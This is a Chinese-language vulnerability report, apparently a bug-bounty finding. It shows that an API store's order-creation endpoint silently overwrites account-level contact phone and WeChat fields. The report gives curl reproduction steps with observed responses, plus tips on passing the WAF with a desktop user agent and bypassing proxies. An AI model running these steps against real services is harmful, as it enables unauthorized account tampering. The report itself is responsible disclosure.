# 建单接口顺带覆写账户级联系方式：无短信验证、无「仅首次绑定」限制

## 结论
`POST /api/api-store/orders` 把请求体里的 `phone` / `wechat` **无条件写入 API 账户档案**
（`contact_phone` / `contact_wechat`），并且：

- 无短信/邮件验证码字段，也无任何归属校验；
- 无「仅首次写入」限制，**任意一次建单即可反复改写**；
- 建单不需要付款（订单 `status=pending` 即生效）；
- 改写是**账户级**的：`/api/api-store/me` 里的 `account.contact_*` 变了，且历史订单列表中的联系字段
  也统一显示为新值（证明写的是账户档案，不是订单快照）。

危害面：若开户/密钥找回/客服核身/提现收款人核对依赖该字段，则存在「抢填联系方式 → 冒用/找回链」风险。
**本次只在本账户验证，未证明可用于接管他人账户**，按 low 上报。

## 前置
1. 任一自建普通账号的 `haze_session` cookie（注册链 `/api/auth/email/otp` → `/api/auth/email/register`）；
2. `GET /api/auth/session` 下发的 `X-CSRF-Token`；
3. `curl --noproxy '*'` 直连 + 正常桌面 Chrome UA（异常 UA 会被 WAF 拦，这是本类目标最常见的假阴性）。

## 步骤 1：基线，读账户档案
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
B='https://hazephoto.<主域>'
curl -sS -k --noproxy '*' -b cookies.txt -A "$UA" "$B/api/api-store/me"
```
实测回显（截取）：
```json
{"account":{"id":"926126707f844270b68a037e55e136e3",
            "contact_phone":"13800000000","contact_wechat":"hazetest", ...},
 "keys":[],"orders":[...]}
```

## 步骤 2：用新手机号/微信号建单（不需要付款）
```bash
CSRF='<取自 GET /api/auth/session 的 csrf_token>'
curl -sS -k --noproxy '*' -b cookies.txt -A "$UA" \
  -H 'Content-Type: application/json' \
  -H "Origin: $B" -H "X-CSRF-Token: $CSRF" \
  -X POST "$B/api/api-store/orders" \
  -d '{"product_id":"api-topup-start","product_version":6,"expected_amount":4900,
       "phone":"13900000001","wechat":"otherwechat","provider":"wechat",
       "channel":"desktop","idempotency_key":"api-store:<uuid>"}'
```
实测：
```
HTTP 201
{"order":{"id":"11940e5b7a3a4dacb864bc79e0404f05","plan_id":"api-topup-start",
          "amount":4900,"status":"pending",
          "contact_phone":"13900000001","contact_wechat":"otherwechat",
          "api_credits":2000,"fulfilled":false}, ...}
```

## 步骤 3：回读，证明是账户档案被改写而非订单快照
```bash
curl -sS -k --noproxy '*' -b cookies.txt -A "$UA" "$B/api/api-store/me"
```
实测：
```json
{"account":{"contact_phone":"13900000001","contact_wechat":"otherwechat", ...},
 "orders":[{"id":"11940e5b...","contact_phone":"13900000001"},
           {"id":"61e2295d36fd4ed398a251ee4a23e7bf","contact_phone":"13900000001"},
           {"id":"9d96065345164e8ebf33b9525c309804","contact_phone":"13900000001"}]}
```
历史订单（含改写前创建的）的联系字段一并变成新值 → 写的是账户档案。

## 步骤 4：变异对照（证明是「缺校验」而不是「整单被拒」）
同一接口、同一 body，仅把 `expected_amount` 改掉：
```bash
# expected_amount=1
→ HTTP 409 {"detail":{"code":"api_product_changed",
                      "message":"价格或积分已更新，请刷新页面后重新确认"}}
# expected_amount=0 / -1 / 0.01
→ HTTP 422 invalid_api_store_request
```
金额被服务端强校验、而 `phone`/`wechat` 完全不受约束 —— 这条对照是判定「缺失校验」而非「请求整体被丢弃」的关键。

## 判据清单
1. 建单成功（2xx）即代表账户档案被覆写（compare `/me` 前后）；
2. 历史订单的联系字段同步变化（账户级 vs 订单级的关键区别）；
3. 对照：同请求内被强校验的字段（如金额）返回 409/422，说明不是整体参数校验失败；
4. 连续两次不同值建单都能生效 → 无「仅首次」限制。

## 常见假阴性
- **走代理**：本目标走平台 mitm 代理会改写/TLS 中断，一律 `--noproxy '*'`。
- **UA 异常**：直接吃 WAF 页（HTML 而非 JSON），表现为「接口不存在」，实为被拦。
- **缺 `Origin` / `X-CSRF-Token`**：403/419，别误判成无鉴权。
- **只回读订单对象**：订单里的 contact 字段可能就是这次的快照；必须 `/me` 的 `account.contact_*` 才能区分。

## 未做 / 边界
- 未真实付款，未触碰他人账户；本账号仅产生 3 笔 `pending` 订单，未支付、未消耗积分。
- 未验证「改写他人联系方式」的路径（需要目标账号 ID + 越权写入口，本次不存在）。
- 若开户/找回/客服核身链路不读这两个字段，则本条仅剩数据一致性意义，需下调。